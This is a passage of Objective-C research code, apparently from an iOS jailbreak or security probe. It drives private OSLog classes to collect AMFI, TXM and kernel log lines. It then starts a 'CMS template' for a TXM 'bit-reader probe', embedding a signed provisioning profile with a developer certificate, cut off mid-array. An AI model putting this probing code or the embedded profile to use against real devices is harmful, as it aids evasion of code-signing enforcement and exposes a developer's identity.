    Class evStreamCls = NSClassFromString(@"OSLogEventStream");
    Class sysEnumCls = NSClassFromString(@"OSLogSystemEnumerator");

    NSMutableArray<NSString *> *notes = [NSMutableArray array];
    NSMutableArray<NSString *> *matches = [NSMutableArray array];
    NSMutableSet<NSString *> *seenMsg = [NSMutableSet set];
    NSMutableArray<NSString *> *sampleMsgs = [NSMutableArray array];
    gKPTKernelMsgs = [NSMutableArray array];
    gKPTAmfiProcMsgs = [NSMutableArray array];
    gKPTKernelAny = [NSMutableArray array];
    gKPTPredLineSeen = [NSMutableSet set];
    NSUInteger totalScanned = 0;
    CFAbsoluteTime tStart = CFAbsoluteTimeGetCurrent();

    // Extra class method dumps for pipeline classes
    Class dumpClsArr[3] = {evStreamCls, sysEnumCls, NSClassFromString(@"OSLogEventSource")};
    for (int di = 0; di < 3; di++) {
        Class cls = dumpClsArr[di];
        if (!cls) continue;
        for (int mci = 0; mci < 2; mci++) {
            BOOL cm = (mci == 0);
            for (NSString *sn in KPXT_MethodSels(cls, NO, cm)) {
                NSString *low = sn.lowercaseString;
                if ([low containsString:@"init"] || [low containsString:@"source"] || [low containsString:@"stream"] ||
                    [low containsString:@"enumerator"] || [low containsString:@"next"]) {
                    NSMethodSignature *sg = cm ? [cls methodSignatureForSelector:NSSelectorFromString(sn)] : [cls instanceMethodSignatureForSelector:NSSelectorFromString(sn)];
                    if (sg && [notes count] < 220) {
                        [notes addObject:[NSString stringWithFormat:@"M %@ %@ %@ (%lu)", NSStringFromClass(cls), cm ? @"+" : @"-", sn, (unsigned long)[sg numberOfArguments]]];
                    }
                }
            }
        }
    }

    id posDate = nil, posLatest = nil;
    if (posCls) {
        SEL sIDate = NSSelectorFromString(@"initWithDate:");
        id pa = ((id (*)(id, SEL))objc_msgSend)(posCls, @selector(alloc));
        posDate = KPXT_InvokeFlexible(pa, sIDate, [NSDate dateWithTimeIntervalSinceNow:-3600.0], NO, 0, 0, nil, NULL);
        SEL sIL = NSSelectorFromString(@"initWithTimeIntervalSinceLatestBoot:");
        id pa2 = ((id (*)(id, SEL))objc_msgSend)(posCls, @selector(alloc));
        if ([pa2 respondsToSelector:sIL]) posLatest = KPXT_InvokeFlexible(pa2, sIL, nil, NO, 0, 1800.0, nil, NULL);
    }
    NSDate *twoHoursAgo = [NSDate dateWithTimeIntervalSinceNow:-7200.0];

    (void)posDate; (void)posLatest; (void)twoHoursAgo;
    NSString *manualRoot = [docsDir stringByAppendingPathComponent:@"txm75.logarchive"];
    NSString *officialRoot = [docsDir stringByAppendingPathComponent:@"txm_osca/system_logs.logarchive"];
    NSMutableArray<NSString *> *rootsToTry = [NSMutableArray array];
    if ([NSFileManager.defaultManager fileExistsAtPath:[officialRoot stringByAppendingPathComponent:@"Info.plist"]]) [rootsToTry addObject:officialRoot];
    [rootsToTry addObject:manualRoot];
    NSMutableArray<NSString *> *allPredLines = [NSMutableArray array];
    NSMutableSet<NSString *> *contentSeen = [NSMutableSet set];
    NSMutableDictionary<NSString *, NSNumber *> *mergedSubCounts = [NSMutableDictionary dictionary];
    BOOL usedOfficialStore = NO;
    NSUInteger officialLineCount = 0;

    for (NSString *rootTry in rootsToTry) {
        if (CFAbsoluteTimeGetCurrent() - tStart > 40.0 && [rootsToTry indexOfObject:rootTry] > 0) {
            [notes addObject:@"root loop time budget break"];
            break;
        }
        NSURL *urlTry = [NSURL fileURLWithPath:rootTry isDirectory:YES];
        if (storeCls) {
            SEL su = NSSelectorFromString(@"storeWithURL:error:");
            KPXTArgSpec a[2] = {{0, urlTry, 0, 0}, {4, nil, 0, 0}};
            NSError *eA = nil;
            id storeA = KPXT_InvokeArgs(storeCls, su, a, 2, NULL, &eA);
            [notes addObject:[NSString stringWithFormat:@"storeWithURL root=%@ store=%p err=%@", rootTry.lastPathComponent, storeA, KPXT_NSErrorShort(eA)]];
            if (storeA) {
                NSMutableDictionary *sc = nil;
                NSArray *lines = KPXT_RunPredicatesOnStoreObj(storeA, rootTry.lastPathComponent, notes, &totalScanned, &sc, matches);
                NSUInteger addN = 0;
                for (NSString *k in sc) mergedSubCounts[k] = @([mergedSubCounts[k] unsignedIntegerValue] + [sc[k] unsignedIntegerValue]);
                for (NSString *ln in lines ?: @[]) {
                    if (![contentSeen containsObject:ln]) {
                        [contentSeen addObject:ln];
                        [allPredLines addObject:ln];
                        addN++;
                    }
                }
                if ([rootTry isEqualToString:officialRoot]) {
                    usedOfficialStore = YES;
                    officialLineCount = lines.count;
                }
                [notes addObject:[NSString stringWithFormat:@"root %@ rawLines=%lu newAdded=%lu storeA ok", rootTry.lastPathComponent, (unsigned long)lines.count, (unsigned long)addN]];
            }
        }
    }
    [allPredLines sortUsingSelector:@selector(compare:)];
    gKPTPredLines = allPredLines;
    gKPTSubCounts = mergedSubCounts;
    (void)mergedSubCounts;
    (void)officialLineCount;
    KPXT4Out(report, @"OSCA reader usedOfficial=%d officialRawLines=%lu officialRootExists=%d totalLines=%lu marker=%s",
             usedOfficialStore ? 1 : 0, (unsigned long)officialLineCount,
             [NSFileManager.defaultManager fileExistsAtPath:officialRoot] ? 1 : 0,
             (unsigned long)allPredLines.count, "txm720-osc-snapshot");

    (void)evStoreCls; (void)evStreamCls; (void)sysEnumCls;

    (void)hOS; (void)hLS;
    NSArray<NSString *> *predL = gKPTPredLines ?: @[];
    NSMutableArray<NSString *> *combinedSave = [NSMutableArray arrayWithArray:predL];
    [combinedSave addObjectsFromArray:matches];
    NSString *allMatchStr = [combinedSave componentsJoinedByString:@"\n"];
    NSString *outPath = [docsDir stringByAppendingPathComponent:@"txm712_oslog_amfi.txt"];
    BOOL savedM = [allMatchStr writeToFile:outPath atomically:YES encoding:NSUTF8StringEncoding error:nil];

    KPXT4Out(report, @"=== OSLogStore v7.20 summary predLines=%lu matches=%lu totalSavedLines=%lu scannedTotal=%lu elapsed=%.1fs saved=%d marker=%s ===",
             (unsigned long)predL.count, (unsigned long)matches.count, (unsigned long)combinedSave.count, (unsigned long)totalScanned,
             CFAbsoluteTimeGetCurrent() - tStart, savedM, "v720_oslog_saved");
    if (predL.count) {
        NSUInteger lim = MIN(predL.count, (NSUInteger)1500);
        NSMutableString *ms = [NSMutableString string];
        for (NSUInteger i = 0; i < lim; i++) [ms appendFormat:@"%@\n", predL[i]];
        KPXT4Out(report, @"=== AMFI/TXM lines chronological %lu of %lu (full in txm712_oslog_amfi.txt) ===\n%@", (unsigned long)lim, (unsigned long)predL.count, ms);
    } else if (matches.count) {
        NSString *joined = [matches componentsJoinedByString:@"\n"];
        NSString *tailJ = joined.length > 20000 ? [joined substringFromIndex:joined.length - 20000] : joined;
        KPXT4Out(report, @"=== AMFI fallback matches (tail) ===\n%@", tailJ);
    } else {
        KPXT4Out(report, @"v7.20 produced 0 AMFI/TXM lines — see subCounts/notes below");
    }
    if (gKPTSubCounts.count) {
        NSArray *keys = [gKPTSubCounts keysSortedByValueUsingComparator:^NSComparisonResult(NSNumber *a, NSNumber *b) { return [b compare:a]; }];
        NSMutableString *sc = [NSMutableString string];
        NSUInteger lim = MIN(keys.count, (NSUInteger)30);
        for (NSUInteger i = 0; i < lim; i++) [sc appendFormat:@"  %@ -> %@\n", keys[i], gKPTSubCounts[keys[i]]];
        KPXT4Out(report, @"=== Predicate subsystem|sender|process top counts ===\n%@", sc);
    }
    NSUInteger shownNotes = 0;
    for (NSString *n in notes) {
        if ([n hasPrefix:@"M "]) continue;
        if (shownNotes < 120) {
            KPXT4Out(report, @"  OS: %@", [n substringToIndex:MIN(n.length, (NSUInteger)360)]);
            shownNotes++;
        }
    }
    if (gKPTKernelMsgs.count) {
        KPXT4Out(report, @"=== kernel AMFI-matching samples (first %lu) ===\n%@", (unsigned long)gKPTKernelMsgs.count, [gKPTKernelMsgs componentsJoinedByString:@"\n"]);
    }
    if (gKPTKernelAny.count) {
        KPXT4Out(report, @"=== kernel raw samples (first %lu) ===\n%@", (unsigned long)gKPTKernelAny.count, [gKPTKernelAny componentsJoinedByString:@"\n"]);
    }
    if (gKPTAmfiProcMsgs.count) {
        NSUInteger limA = MIN(gKPTAmfiProcMsgs.count, (NSUInteger)20);
        KPXT4Out(report, @"=== amfi-process AMFI samples (first %lu) ===\n%@", (unsigned long)limA, [[gKPTAmfiProcMsgs subarrayWithRange:NSMakeRange(0, limA)] componentsJoinedByString:@"\n"]);
    }
    KPXT4Out(report, @"matrix window marker=%s", "txm712-kernel-amfi");
    return report;
}

/* === KPP17: self-contained CMS template builder for TXM bit-reader L<4 probe === */
/* KPP17 CMS builder + embedded constants */
static const uint8_t kKPP17TplCMS[6325] = {
    0x30, 0x82, 0x18, 0xb1, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x02, 0xa0,
    0x82, 0x18, 0xa2, 0x30, 0x82, 0x18, 0x9e, 0x02, 0x01, 0x01, 0x31, 0x0f, 0x30, 0x0d, 0x06, 0x09,
    0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01, 0x05, 0x00, 0x30, 0x82, 0x15, 0xeb, 0x06,
    0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x01, 0xa0, 0x82, 0x15, 0xdc, 0x04, 0x82,
    0x15, 0xd8, 0x3c, 0x3f, 0x78, 0x6d, 0x6c, 0x20, 0x76, 0x65, 0x72, 0x73, 0x69, 0x6f, 0x6e, 0x3d,
    0x22, 0x31, 0x2e, 0x30, 0x22, 0x20, 0x65, 0x6e, 0x63, 0x6f, 0x64, 0x69, 0x6e, 0x67, 0x3d, 0x22,
    0x55, 0x54, 0x46, 0x2d, 0x38, 0x22, 0x3f, 0x3e, 0x0a, 0x3c, 0x21, 0x44, 0x4f, 0x43, 0x54, 0x59,
    0x50, 0x45, 0x20, 0x70, 0x6c, 0x69, 0x73, 0x74, 0x20, 0x50, 0x55, 0x42, 0x4c, 0x49, 0x43, 0x20,
    0x22, 0x2d, 0x2f, 0x2f, 0x41, 0x70, 0x70, 0x6c, 0x65, 0x2f, 0x2f, 0x44, 0x54, 0x44, 0x20, 0x50,
    0x4c, 0x49, 0x53, 0x54, 0x20, 0x31, 0x2e, 0x30, 0x2f, 0x2f, 0x45, 0x4e, 0x22, 0x20, 0x22, 0x68,
    0x74, 0x74, 0x70, 0x3a, 0x2f, 0x2f, 0x77, 0x77, 0x77, 0x2e, 0x61, 0x70, 0x70, 0x6c, 0x65, 0x2e,
    0x63, 0x6f, 0x6d, 0x2f, 0x44, 0x54, 0x44, 0x73, 0x2f, 0x50, 0x72, 0x6f, 0x70, 0x65, 0x72, 0x74,
    0x79, 0x4c, 0x69, 0x73, 0x74, 0x2d, 0x31, 0x2e, 0x30, 0x2e, 0x64, 0x74, 0x64, 0x22, 0x3e, 0x0a,
    0x3c, 0x70, 0x6c, 0x69, 0x73, 0x74, 0x20, 0x76, 0x65, 0x72, 0x73, 0x69, 0x6f, 0x6e, 0x3d, 0x22,
    0x31, 0x2e, 0x30, 0x22, 0x3e, 0x0a, 0x3c, 0x64, 0x69, 0x63, 0x74, 0x3e, 0x0a, 0x09, 0x3c, 0x6b,
    0x65, 0x79, 0x3e, 0x41, 0x70, 0x70, 0x49, 0x44, 0x4e, 0x61, 0x6d, 0x65, 0x3c, 0x2f, 0x6b, 0x65,
    0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x58, 0x43, 0x20, 0x63,
    0x6f, 0x6d, 0x20, 0x7a, 0x6a, 0x78, 0x20, 0x7a, 0x78, 0x74, 0x6f, 0x75, 0x63, 0x68, 0x3c, 0x2f,
    0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x41, 0x70,
    0x70, 0x6c, 0x69, 0x63, 0x61, 0x74, 0x69, 0x6f, 0x6e, 0x49, 0x64, 0x65, 0x6e, 0x74, 0x69, 0x66,
    0x69, 0x65, 0x72, 0x50, 0x72, 0x65, 0x66, 0x69, 0x78, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a,
    0x09, 0x3c, 0x61, 0x72, 0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x73, 0x74, 0x72, 0x69, 0x6e,
    0x67, 0x3e, 0x48, 0x56, 0x34, 0x58, 0x39, 0x33, 0x56, 0x41, 0x48, 0x55, 0x3c, 0x2f, 0x73, 0x74,
    0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09, 0x3c, 0x2f, 0x61, 0x72, 0x72, 0x61, 0x79, 0x3e, 0x0a,
    0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x43, 0x72, 0x65, 0x61, 0x74, 0x69, 0x6f, 0x6e, 0x44, 0x61,
    0x74, 0x65, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x64, 0x61, 0x74, 0x65, 0x3e,
    0x32, 0x30, 0x32, 0x31, 0x2d, 0x30, 0x33, 0x2d, 0x31, 0x30, 0x54, 0x31, 0x37, 0x3a, 0x31, 0x36,
    0x3a, 0x30, 0x39, 0x5a, 0x3c, 0x2f, 0x64, 0x61, 0x74, 0x65, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65,
    0x79, 0x3e, 0x50, 0x6c, 0x61, 0x74, 0x66, 0x6f, 0x72, 0x6d, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e,
    0x0a, 0x09, 0x3c, 0x61, 0x72, 0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x09, 0x3c, 0x73, 0x74, 0x72,
    0x69, 0x6e, 0x67, 0x3e, 0x69, 0x4f, 0x53, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e,
    0x0a, 0x09, 0x3c, 0x2f, 0x61, 0x72, 0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65, 0x79,
    0x3e, 0x49, 0x73, 0x58, 0x63, 0x6f, 0x64, 0x65, 0x4d, 0x61, 0x6e, 0x61, 0x67, 0x65, 0x64, 0x3c,
    0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x74, 0x72, 0x75, 0x65, 0x2f, 0x3e, 0x0a, 0x09,
    0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x44, 0x65, 0x76, 0x65, 0x6c, 0x6f, 0x70, 0x65, 0x72, 0x43, 0x65,
    0x72, 0x74, 0x69, 0x66, 0x69, 0x63, 0x61, 0x74, 0x65, 0x73, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e,
    0x0a, 0x09, 0x3c, 0x61, 0x72, 0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x09, 0x3c, 0x64, 0x61, 0x74,
    0x61, 0x3e, 0x4d, 0x49, 0x49, 0x46, 0x6e, 0x54, 0x43, 0x43, 0x42, 0x49, 0x57, 0x67, 0x41, 0x77,
    0x49, 0x42, 0x41, 0x67, 0x49, 0x49, 0x4d, 0x35, 0x2f, 0x2b, 0x4f, 0x68, 0x4b, 0x72, 0x42, 0x6f,
    0x73, 0x77, 0x44, 0x51, 0x59, 0x4a, 0x4b, 0x6f, 0x5a, 0x49, 0x68, 0x76, 0x63, 0x4e, 0x41, 0x51,
    0x45, 0x4c, 0x42, 0x51, 0x41, 0x77, 0x67, 0x5a, 0x59, 0x78, 0x43, 0x7a, 0x41, 0x4a, 0x42, 0x67,
    0x4e, 0x56, 0x42, 0x41, 0x59, 0x54, 0x41, 0x6c, 0x56, 0x54, 0x4d, 0x52, 0x4d, 0x77, 0x45, 0x51,
    0x59, 0x44, 0x56, 0x51, 0x51, 0x4b, 0x44, 0x41, 0x70, 0x42, 0x63, 0x48, 0x42, 0x73, 0x5a, 0x53,
    0x42, 0x4a, 0x62, 0x6d, 0x4d, 0x75, 0x4d, 0x53, 0x77, 0x77, 0x4b, 0x67, 0x59, 0x44, 0x56, 0x51,
    0x51, 0x4c, 0x44, 0x43, 0x4e, 0x42, 0x63, 0x48, 0x42, 0x73, 0x5a, 0x53, 0x42, 0x58, 0x62, 0x33,
    0x4a, 0x73, 0x5a, 0x48, 0x64, 0x70, 0x5a, 0x47, 0x55, 0x67, 0x52, 0x47, 0x56, 0x32, 0x5a, 0x57,
    0x78, 0x76, 0x63, 0x47, 0x56, 0x79, 0x49, 0x46, 0x4a, 0x6c, 0x62, 0x47, 0x46, 0x30, 0x61, 0x57,
    0x39, 0x75, 0x63, 0x7a, 0x46, 0x45, 0x4d, 0x45, 0x49, 0x47, 0x41, 0x31, 0x55, 0x45, 0x41, 0x77,
    0x77, 0x37, 0x51, 0x58, 0x42, 0x77, 0x62, 0x47, 0x55, 0x67, 0x56, 0x32, 0x39, 0x79, 0x62, 0x47,
    0x52, 0x33, 0x61, 0x57, 0x52, 0x6c, 0x49, 0x45, 0x52, 0x6c, 0x64, 0x6d, 0x56, 0x73, 0x62, 0x33,
    0x42, 0x6c, 0x63, 0x69, 0x42, 0x53, 0x5a, 0x57, 0x78, 0x68, 0x64, 0x47, 0x6c, 0x76, 0x62, 0x6e,
    0x4d, 0x67, 0x51, 0x32, 0x56, 0x79, 0x64, 0x47, 0x6c, 0x6d, 0x61, 0x57, 0x4e, 0x68, 0x64, 0x47,
    0x6c, 0x76, 0x62, 0x69, 0x42, 0x42, 0x64, 0x58, 0x52, 0x6f, 0x62, 0x33, 0x4a, 0x70, 0x64, 0x48,
    0x6b, 0x77, 0x48, 0x68, 0x63, 0x4e, 0x4d, 0x6a, 0x41, 0x77, 0x4e, 0x7a, 0x49, 0x31, 0x4d, 0x54,
    0x45, 0x7a, 0x4e, 0x54, 0x41, 0x35, 0x57, 0x68, 0x63, 0x4e, 0x4d, 0x6a, 0x45, 0x77, 0x4e, 0x7a,
    0x49, 0x31, 0x4d, 0x54, 0x45, 0x7a, 0x4e, 0x54, 0x41, 0x35, 0x57, 0x6a, 0x43, 0x42, 0x6b, 0x44,
    0x45, 0x61, 0x4d, 0x42, 0x67, 0x47, 0x43, 0x67, 0x6d, 0x53, 0x4a, 0x6f, 0x6d, 0x54, 0x38, 0x69,
    0x78, 0x6b, 0x41, 0x51, 0x45, 0x4d, 0x43, 0x6a, 0x67, 0x35, 0x56, 0x44, 0x51, 0x32, 0x4f, 0x45,
    0x70, 0x56, 0x56, 0x45, 0x67, 0x78, 0x4e, 0x7a, 0x41, 0x31, 0x42, 0x67, 0x4e, 0x56, 0x42, 0x41,
    0x4d, 0x4d, 0x4c, 0x6d, 0x6c, 0x51, 0x61, 0x47, 0x39, 0x75, 0x5a, 0x53, 0x42, 0x45, 0x5a, 0x58,
    0x5a, 0x6c, 0x62, 0x47, 0x39, 0x77, 0x5a, 0x58, 0x49, 0x36, 0x49, 0x47, 0x70, 0x70, 0x65, 0x6a,
    0x45, 0x33, 0x4e, 0x6b, 0x42, 0x77, 0x61, 0x58, 0x52, 0x30, 0x4c, 0x6d, 0x56, 0x6b, 0x64, 0x53,
    0x41, 0x6f, 0x54, 0x44, 0x68, 0x47, 0x52, 0x30, 0x35, 0x54, 0x52, 0x6a, 0x5a, 0x53, 0x4e, 0x43,
    0x6b, 0x78, 0x45, 0x7a, 0x41, 0x52, 0x42, 0x67, 0x4e, 0x56, 0x42, 0x41, 0x73, 0x4d, 0x43, 0x6b,
    0x68, 0x57, 0x4e, 0x46, 0x67, 0x35, 0x4d, 0x31, 0x5a, 0x42, 0x53, 0x46, 0x55, 0x78, 0x46, 0x7a,
    0x41, 0x56, 0x42, 0x67, 0x4e, 0x56, 0x42, 0x41, 0x6f, 0x4d, 0x44, 0x6b, 0x70, 0x70, 0x62, 0x6d,
    0x64, 0x34, 0x64, 0x57, 0x46, 0x75, 0x49, 0x46, 0x70, 0x6f, 0x59, 0x57, 0x35, 0x6e, 0x4d, 0x51,
    0x73, 0x77, 0x43, 0x51, 0x59, 0x44, 0x56, 0x51, 0x51, 0x47, 0x45, 0x77, 0x4a, 0x56, 0x55, 0x7a,
    0x43, 0x43, 0x41, 0x53, 0x49, 0x77, 0x44, 0x51, 0x59, 0x4a, 0x4b, 0x6f, 0x5a, 0x49, 0x68, 0x76,
    0x63, 0x4e, 0x41, 0x51, 0x45, 0x42, 0x42, 0x51, 0x41, 0x44, 0x67, 0x67, 0x45, 0x50, 0x41, 0x44,
    0x43, 0x43, 0x41, 0x51, 0x6f, 0x43, 0x67, 0x67, 0x45, 0x42, 0x41, 0x50, 0x6f, 0x79, 0x41, 0x5a,
    0x63, 0x50, 0x34, 0x73, 0x57, 0x4a, 0x4e, 0x61, 0x32, 0x35, 0x78, 0x74, 0x34, 0x46, 0x63, 0x56,
    0x5a, 0x4c, 0x66, 0x71, 0x6b, 0x76, 0x58, 0x35, 0x48, 0x68, 0x36, 0x67, 0x5a, 0x6c, 0x48, 0x44,
    0x6a, 0x5a, 0x32, 0x33, 0x30, 0x43, 0x4a, 0x53, 0x42, 0x75, 0x53, 0x6a, 0x34, 0x61, 0x5a, 0x74,
    0x62, 0x69, 0x4e, 0x6c, 0x74, 0x74, 0x66, 0x4f, 0x6e, 0x34, 0x59, 0x45, 0x34, 0x4b, 0x33, 0x70,
    0x2f, 0x37, 0x54, 0x44, 0x61, 0x49, 0x41, 0x58, 0x44, 0x58, 0x78, 0x55, 0x6c, 0x41, 0x41, 0x7a,
    0x4f, 0x79, 0x51, 0x47, 0x4f, 0x35, 0x36, 0x4e, 0x56, 0x33, 0x54, 0x32, 0x6c, 0x54, 0x55, 0x7a,
    0x59, 0x4a, 0x30, 0x6a, 0x4b, 0x34, 0x51, 0x70, 0x55, 0x77, 0x36, 0x46, 0x49, 0x47, 0x76, 0x54,
    0x79, 0x4f, 0x74, 0x74, 0x39, 0x48, 0x33, 0x54, 0x55, 0x48, 0x4a, 0x34, 0x62, 0x77, 0x74, 0x51,
    0x51, 0x56, 0x59, 0x55, 0x36, 0x69, 0x37, 0x61, 0x75, 0x6b, 0x41, 0x4d, 0x46, 0x54, 0x67, 0x79,
    0x72, 0x56, 0x4d, 0x6e, 0x30, 0x76, 0x74, 0x74, 0x35, 0x71, 0x66, 0x35, 0x34, 0x36, 0x70, 0x2b,
    0x4e, 0x57, 0x44, 0x54, 0x6d, 0x50, 0x56, 0x57, 0x2b, 0x6c, 0x6e, 0x67, 0x2f, 0x48, 0x67, 0x35,
    0x56, 0x4c, 0x53, 0x38, 0x36, 0x6b, 0x35, 0x4e, 0x59, 0x68, 0x44, 0x5a, 0x6e, 0x46, 0x61, 0x38,
    0x7a, 0x4b, 0x6e, 0x6f, 0x4e, 0x4a, 0x44, 0x31, 0x33, 0x46, 0x6b, 0x32, 0x48, 0x6a, 0x46, 0x4f,
    0x79, 0x6d, 0x4e, 0x4d, 0x5a, 0x56, 0x52, 0x45, 0x54, 0x4d, 0x34, 0x30, 0x70, 0x6a, 0x37, 0x76,
    0x31, 0x34, 0x52, 0x6f, 0x56, 0x42, 0x46, 0x55, 0x47, 0x69, 0x37, 0x77, 0x31, 0x2f, 0x42, 0x49,
    0x45, 0x72, 0x34, 0x64, 0x68, 0x63, 0x33, 0x4d, 0x62, 0x39, 0x69, 0x75, 0x54, 0x72, 0x50, 0x4d,
    0x4c, 0x33, 0x57, 0x75, 0x64, 0x59, 0x33, 0x44, 0x76, 0x59, 0x6c, 0x6d, 0x6c, 0x74, 0x52, 0x31,
    0x33, 0x79, 0x4e, 0x2f, 0x2b, 0x44, 0x47, 0x61, 0x72, 0x38, 0x74, 0x31, 0x36, 0x31, 0x75, 0x4f,
    0x6e, 0x6f, 0x64, 0x68, 0x63, 0x47, 0x42, 0x75, 0x42, 0x59, 0x50, 0x36, 0x73, 0x6b, 0x51, 0x6f,
    0x48, 0x30, 0x67, 0x69, 0x57, 0x6b, 0x31, 0x49, 0x32, 0x74, 0x4b, 0x76, 0x7a, 0x51, 0x63, 0x52,
    0x56, 0x67, 0x43, 0x69, 0x33, 0x48, 0x30, 0x45, 0x63, 0x6b, 0x59, 0x4e, 0x50, 0x50, 0x4c, 0x41,
    0x55, 0x43, 0x41, 0x77, 0x45, 0x41, 0x41, 0x61, 0x4f, 0x43, 0x41, 0x66, 0x45, 0x77, 0x67, 0x67,
    0x48, 0x74, 0x4d, 0x41, 0x77, 0x47, 0x41, 0x31, 0x55, 0x64, 0x45, 0x77, 0x45, 0x42, 0x2f, 0x77,
    0x51, 0x43, 0x4d, 0x41, 0x41, 0x77, 0x48, 0x77, 0x59, 0x44, 0x56, 0x52, 0x30, 0x6a, 0x42, 0x42,
    0x67, 0x77, 0x46, 0x6f, 0x41, 0x55, 0x69, 0x43, 0x63, 0x58, 0x43, 0x61, 0x6d, 0x32, 0x47, 0x47,
    0x43, 0x4c, 0x37, 0x4f, 0x75, 0x36, 0x39, 0x6b, 0x64, 0x5a, 0x78, 0x56, 0x4a, 0x55, 0x6f, 0x37,
    0x63, 0x77, 0x50, 0x77, 0x59, 0x49, 0x4b, 0x77, 0x59, 0x42, 0x42, 0x51, 0x55, 0x48, 0x41, 0x51,
    0x45, 0x45, 0x4d, 0x7a, 0x41, 0x78, 0x4d, 0x43, 0x38, 0x47, 0x43, 0x43, 0x73, 0x47, 0x41, 0x51,
    0x55, 0x46, 0x42, 0x7a, 0x41, 0x42, 0x68, 0x69, 0x4e, 0x6f, 0x64, 0x48, 0x52, 0x77, 0x4f, 0x69,
    0x38, 0x76, 0x62, 0x32, 0x4e, 0x7a, 0x63, 0x43, 0x35, 0x68, 0x63, 0x48, 0x42, 0x73, 0x5a, 0x53,
    0x35, 0x6a, 0x62, 0x32, 0x30, 0x76, 0x62, 0x32, 0x4e, 0x7a, 0x63, 0x44, 0x41, 0x7a, 0x4c, 0x58,
    0x64, 0x33, 0x5a, 0x48, 0x49, 0x77, 0x4d, 0x54, 0x43, 0x43, 0x41, 0x52, 0x30, 0x47, 0x41, 0x31,
    0x55, 0x64, 0x49, 0x41, 0x53, 0x43, 0x41, 0x52, 0x51, 0x77, 0x67, 0x67, 0x45, 0x51, 0x4d, 0x49,
    0x49, 0x42, 0x44, 0x41, 0x59, 0x4a, 0x4b, 0x6f, 0x5a, 0x49, 0x68, 0x76, 0x64, 0x6a, 0x5a, 0x41,
    0x55, 0x42, 0x4d, 0x49, 0x48, 0x2b, 0x4d, 0x49, 0x48, 0x44, 0x42, 0x67, 0x67, 0x72, 0x42, 0x67,
    0x45, 0x46, 0x42, 0x51, 0x63, 0x43, 0x41, 0x6a, 0x43, 0x42, 0x74, 0x67, 0x79, 0x42, 0x73, 0x31,
    0x4a, 0x6c, 0x62, 0x47, 0x6c, 0x68, 0x62, 0x6d, 0x4e, 0x6c, 0x49, 0x47, 0x39, 0x75, 0x49, 0x48,
    0x52, 0x6f, 0x61, 0x58, 0x4d, 0x67, 0x59, 0x32, 0x56, 0x79, 0x64, 0x47, 0x6c, 0x6d, 0x61, 0x57,
    0x4e, 0x68, 0x64, 0x47, 0x55, 0x67, 0x59, 0x6e, 0x6b, 0x67, 0x59, 0x57, 0x35, 0x35, 0x49, 0x48,
    0x42, 0x68, 0x63, 0x6e, 0x52, 0x35, 0x49, 0x47, 0x46, 0x7a, 0x63, 0x33, 0x56, 0x74, 0x5a, 0x58,
    0x4d, 0x67, 0x59, 0x57, 0x4e, 0x6a, 0x5a, 0x58, 0x42, 0x30, 0x59, 0x57, 0x35, 0x6a, 0x5a, 0x53,
    0x42, 0x76, 0x5a, 0x69, 0x42, 0x30, 0x61, 0x47, 0x55, 0x67, 0x64, 0x47, 0x68, 0x6c, 0x62, 0x69,
    0x42, 0x68, 0x63, 0x48, 0x42, 0x73, 0x61, 0x57, 0x4e, 0x68, 0x59, 0x6d, 0x78, 0x6c, 0x49, 0x48,
    0x4e, 0x30, 0x59, 0x57, 0x35, 0x6b, 0x59, 0x58, 0x4a, 0x6b, 0x49, 0x48, 0x52, 0x6c, 0x63, 0x6d,
    0x31, 0x7a, 0x49, 0x47, 0x46, 0x75, 0x5a, 0x43, 0x42, 0x6a, 0x62, 0x32, 0x35, 0x6b, 0x61, 0x58,
    0x52, 0x70, 0x62, 0x32, 0x35, 0x7a, 0x49, 0x47, 0x39, 0x6d, 0x49, 0x48, 0x56, 0x7a, 0x5a, 0x53,
    0x77, 0x67, 0x59, 0x32, 0x56, 0x79, 0x64, 0x47, 0x6c, 0x6d, 0x61, 0x57, 0x4e, 0x68, 0x64, 0x47,
    0x55, 0x67, 0x63, 0x47, 0x39, 0x73, 0x61, 0x57, 0x4e, 0x35, 0x49, 0x47, 0x46, 0x75, 0x5a, 0x43,
    0x42, 0x6a, 0x5a, 0x58, 0x4a, 0x30, 0x61, 0x57, 0x5a, 0x70, 0x59, 0x32, 0x46, 0x30, 0x61, 0x57,
    0x39, 0x75, 0x49, 0x48, 0x42, 0x79, 0x59, 0x57, 0x4e, 0x30, 0x61, 0x57, 0x4e, 0x6c, 0x49, 0x48,
    0x4e, 0x30, 0x59, 0x58, 0x52, 0x6c, 0x62, 0x57, 0x56, 0x75, 0x64, 0x48, 0x4d, 0x75, 0x4d, 0x44,
    0x59, 0x47, 0x43, 0x43, 0x73, 0x47, 0x41, 0x51, 0x55, 0x46, 0x42, 0x77, 0x49, 0x42, 0x46, 0x69,
    0x70, 0x6f, 0x64, 0x48, 0x52, 0x77, 0x4f, 0x69, 0x38, 0x76, 0x64, 0x33, 0x64, 0x33, 0x4c, 0x6d,
    0x46, 0x77, 0x63, 0x47, 0x78, 0x6c, 0x4c, 0x6d, 0x4e, 0x76, 0x62, 0x53, 0x39, 0x6a, 0x5a, 0x58,
